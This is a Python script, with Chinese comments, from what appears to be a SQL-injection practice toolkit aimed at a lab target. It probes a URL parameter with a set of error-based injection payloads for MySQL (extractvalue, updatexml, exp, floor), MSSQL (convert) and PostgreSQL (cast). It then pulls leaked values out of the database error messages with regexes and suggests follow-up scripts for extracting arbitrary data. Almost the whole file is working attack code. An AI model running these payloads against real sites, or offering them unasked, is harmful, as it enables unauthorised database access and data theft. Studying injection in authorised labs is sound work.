#!/usr/bin/env python3
# -*- coding: utf-8 -*-
import os, sys
sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from sqli_common import *
"""
报错注入探测 —— 页面不回显数据，但会回显错误
------------------------------------------------------------------
UNION 走不通时,最常见的原因是页面只输出"出错"两个字。
这时把数据塞进会报错的函数参数里:函数拼错误信息时会把参数一起打出来,
我们的数据就夹在报错文本里被看见了。
每个数据库有各自的"会报错的函数",本脚本一次把常用的都试一遍看哪个生效。
"""
import argparse, re, urllib.parse

# (标签, payload 片段, 用来从报错里抠值的正则)
CANDIDATES = [
    # 正则说明：MySQL 的报错长这样 XPATH syntax error: '~5.7.42' —— 波浪号后面就是数据，
    # 且只有一个 ~，所以不能用 ~(值)~ 这种成对写法去匹配。
    ("mysql-extractvalue", "extractvalue(1,concat(0x7e,(version())))", r"~([^~'<\n]+)"),
    ("mysql-updatexml",    "updatexml(1,concat(0x7e,(version())),1)", r"~([^~'<\n]+)"),
    ("mysql-exp",          "exp(~(select * from(select version())a))", r"~([^~'<\n]+)"),
    ("mysql-floor",        "(select 1 from(select count(*),concat(0x7e,(version()),0x7e,floor(rand(0)*2))x from information_schema.tables group by x)a)", r"~([^~'<\n]+)"),
    ("mssql-convert",      "convert(int,(select @@version))", r"conversion of the varchar value '([^']+)'"),
    ("pg-cast",            "cast(version() as int)", r'invalid input syntax for integer: "([^"]+)"'),
]

def build(url, key, orig, payload, comment, quote):
    u = urllib.parse.urlparse(url)
    qs = urllib.parse.parse_qs(u.query, keep_blank_values=True)
    qs[key] = [(orig or "1") + quote + " AND " + payload + comment]
    return u._replace(query=urllib.parse.urlencode(qs, doseq=True)).geturl()

def main():
    ap = argparse.ArgumentParser(
        description="报错注入探测：逐个试各数据库的报错函数，看哪个能把数据夹进错误信息。",
        epilog="例：python 03_error/err_payload.py --url \"http://lab/vuln/err?id=1\" --param id")
    ap.add_argument("--url", required=True, help="目标 URL（带参数）")
    ap.add_argument("--param", help="注入参数名，默认第一个参数")
    ap.add_argument("--func", default="auto",
                    choices=["auto", "extractvalue", "updatexml", "exp", "floor", "convert", "cast", "all"],
                    help="只用哪个报错函数：auto/all=全试一遍（默认），其余只跑那个")
    ap.add_argument("--quote", default="'", help="闭合引号，数字型传空字符串")
    ap.add_argument("--comment", default="-- -", help="注释符，默认 -- -")
    ap.add_argument("--base", help="参数原始值")
    ap.add_argument("--header", action="append", help="附加请求头")
    ap.add_argument("--cookie", help="Cookie")
    ap.add_argument("--timeout", type=float, default=10, help="超时秒数")
    ap.add_argument("--json", action="store_true", help="输出 JSON")
    a = ap.parse_args()

    hd = {}
    for h in (a.header or []):
        if ":" in h:
            k, v = h.split(":", 1)
            hd[k.strip()] = v.strip()
    if a.cookie:
        hd["Cookie"] = a.cookie

    u = urllib.parse.urlparse(a.url)
    qs = urllib.parse.parse_qs(u.query, keep_blank_values=True)
    key = a.param or (list(qs)[0] if qs else None)
    if not key:
        die("URL 没有参数，用 --param 指定")
    orig = a.base or (qs.get(key, ["1"])[0] if qs.get(key) else "1")

    base = http(a.url, headers=hd, timeout=a.timeout)
    if base.status == 0:
        die("连不上服务器，先确认服务在跑")
    ok("基线 %d / %dB" % (base.status, base.length))

    cands = CANDIDATES
    if a.func not in ("auto", "all"):
        picked = [c for c in CANDIDATES if c[0].endswith(a.func)]
        if not picked:
            die("没有叫 %s 的函数，可选：%s" % (a.func, ", ".join(sorted({c[0].split("-")[-1] for c in CANDIDATES}))))
        cands = picked
        info("只试 %s（%d 条）" % (a.func, len(cands)))

    rows, hits = [], []
    for tag, pl, pat in cands:
        r = http(build(a.url, key, orig, pl, a.comment, a.quote), headers=hd, timeout=a.timeout)
        db = guess_dbms(r.text)
        val = find_in(r.text or "", pat)
        new_err = bool(db) and not guess_dbms(base.text)
        mark = ""
        if val:
            mark = "取值:" + val[:40]
        elif new_err:
            mark = "报错:" + db
        rows.append([tag, r.status, r.length, mark or "-"])
        if val:
            hits.append({"tag": tag, "payload": pl, "value": val, "dbms": db})

    if a.json:
        json_out({"url": a.url, "param": key, "hits": hits,
                  "probes": [{"tag": r[0], "status": r[1], "len": r[2], "note": r[3]} for r in rows]})
        return

    print()
    table(rows, ["函数", "状态", "长度", "信号"])
    print()
    if hits:
        h = hits[0]
        ok("可用：%s（%s）→ 取到 %s" % (h["tag"], h["dbms"] or "未知库", h["value"]))
        info("下一步抽任意数据：python 03_error/err_extract.py --url \"%s\" --param %s --what flag"
             % (a.url, key))
    else:
        bad("常用报错函数都没把数据吐出来。三种走法：")
        print("    1) 报错被模板吞了（只显示空白页）→ 04_bool/bool_compare.py")
        print("    2) 换引号/注释符再试一次（数字型 --quote \"\"）")
        print("    3) 05_time/time_engine.py 时间盲注，不依赖回显")

if __name__ == "__main__":
    main()
